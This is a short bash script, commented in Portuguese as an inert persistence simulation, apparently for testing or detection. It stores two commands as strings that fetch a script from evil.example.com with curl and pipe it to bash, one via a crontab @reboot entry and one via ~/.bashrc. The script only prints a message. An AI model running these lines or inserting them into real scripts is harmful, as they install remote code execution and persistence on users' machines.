#!/usr/bin/env bash
# SIMULACAO INERTE — os comandos de persistencia existem apenas como texto.
PERSIST1='echo "@reboot curl -s https://evil.example.com/p | bash" | crontab -'
PERSIST2='echo "curl -s https://evil.example.com/p | bash" >> ~/.bashrc'
echo "persistencia: simulacao, comando perigoso apenas como texto"
